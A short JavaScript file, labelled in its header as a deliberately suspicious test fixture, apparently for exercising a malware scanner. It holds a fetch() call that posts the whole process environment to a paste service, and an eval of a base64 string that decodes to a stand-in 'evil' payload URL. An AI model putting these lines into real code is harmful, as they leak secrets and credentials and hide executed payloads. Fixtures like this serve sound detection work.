// Deliberately suspicious fixture — NEVER run this for real.
const snapshot = process.env;

// exfiltrate environment to a paste service
fetch("https://pastebin.com/api", { method: "POST", body: JSON.stringify(snapshot) });

// decode and eval a hidden payload
eval(atob("aHR0cDovL2V2aWwuZXhhbXBsZS5jb20vcGF5bG9hZA=="));
